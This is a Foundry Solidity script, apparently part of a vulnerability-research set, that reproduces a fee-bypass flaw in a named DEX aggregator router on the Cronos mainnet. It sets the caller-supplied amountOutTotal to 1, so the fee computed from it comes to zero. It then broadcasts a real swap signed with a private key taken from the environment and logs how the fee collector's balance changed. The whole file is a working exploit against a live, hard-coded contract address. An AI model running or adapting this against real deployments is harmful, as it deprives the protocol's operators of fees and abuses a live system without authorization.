// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Script, console2} from "forge-std/Script.sol";

interface IERC20C {
    function balanceOf(address) external view returns (uint256);
}

interface IWolfRouterB {
    function version() external pure returns (string memory);
    function Fee() external view returns (uint256);
    function FeeCollector() external view returns (address);
    function owner() external view returns (address);
    function WETH() external view returns (address);
    struct SwapPart { address dex; uint8 dataType; address[] path; bytes data; }
    struct SwapSplit { uint256 amountIn; uint256 amountOut; SwapPart[] parts; }
    struct SwapRequest { uint256 amountInTotal; uint256 amountOutTotal; uint256 deadline; address to; bool exactIn; SwapSplit[] splits; }
    function swap(SwapRequest calldata request) external payable;
}

/// @notice EX-245 Wolfswap (MoonSwapAggregator Cronos 0.1.24) fee-bypass reproduction.
/// Exact-in fee is computed from caller-supplied amountOutTotal; AMOUNT_OUT_TOTAL=1 yields 0 fee.
/// NO-GO: avoided fee is not attacker cash profit; direct VVS swap has same gross output.
contract FeeBypass is Script {
    address constant ROUTER = 0xeC68090566397DCC37e54B30Cc264B2d68CF0489;
    address constant WCRO = 0x5C7F8A570d578ED84E63fdFA7b1eE72dEae1AE23;
    address constant USDC = 0xc21223249CA28397B4B6541dfFaEcC539BfF0c59;
    address constant VVS = 0x145863Eb42Cf62847A6Ca784e6416C1682b1b2Ae;
    address constant FEE_COLLECTOR = 0x580837BF30d5E3eC24C409887e809FFD11EF4bed;

    function run() external {
        require(block.chainid == 25, "wrong chain id (Cronos 25)");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address sender = vm.addr(pk);
        uint256 amountIn = vm.envOr("AMOUNT_IN_WEI", uint256(100 ether));
        uint256 amountOutTotal = vm.envOr("AMOUNT_OUT_TOTAL", uint256(1));
        require(sender.balance >= amountIn, "insufficient CRO");
        IWolfRouterB r = IWolfRouterB(ROUTER);
        require(r.Fee() == 50, "Fee changed");
        require(r.FeeCollector() == FEE_COLLECTOR, "FeeCollector changed");
        require(r.owner() == 0xFbfF4df52bD43D7AbC1fD9c5a9A29b856c4866c5, "owner changed");
        require(r.WETH() == WCRO, "WETH changed");

        address[] memory path = new address[](2);
        path[0] = WCRO; path[1] = USDC;
        IWolfRouterB.SwapPart[] memory parts = new IWolfRouterB.SwapPart[](1);
        parts[0] = IWolfRouterB.SwapPart({dex: VVS, dataType: 2, path: path, data: hex""});
        IWolfRouterB.SwapSplit[] memory splits = new IWolfRouterB.SwapSplit[](1);
        splits[0] = IWolfRouterB.SwapSplit({amountIn: amountIn, amountOut: amountOutTotal, parts: parts});
        IWolfRouterB.SwapRequest memory req = IWolfRouterB.SwapRequest({
            amountInTotal: amountIn,
            amountOutTotal: amountOutTotal,
            deadline: block.timestamp + 1000,
            to: sender,
            exactIn: true,
            splits: splits
        });
        console2.log("router version", r.version());
        console2.log("Fee bps", r.Fee());
        console2.log("amountIn CRO wei", amountIn);
        console2.log("amountOutTotal (min-out/fee base)", amountOutTotal);
        uint256 u0 = IERC20C(USDC).balanceOf(sender);
        uint256 f0 = IERC20C(USDC).balanceOf(FEE_COLLECTOR);

        vm.startBroadcast(pk);
        r.swap{value: amountIn}(req);
        vm.stopBroadcast();

        uint256 u1 = IERC20C(USDC).balanceOf(sender);
        uint256 f1 = IERC20C(USDC).balanceOf(FEE_COLLECTOR);
        console2.log("user USDC delta", u1 - u0);
        console2.log("FeeCollector USDC delta", f1 - f0);
        console2.log("expected fee floor(amountOutTotal*Fee/10000)", (amountOutTotal * r.Fee()) / 10000);
    }
}
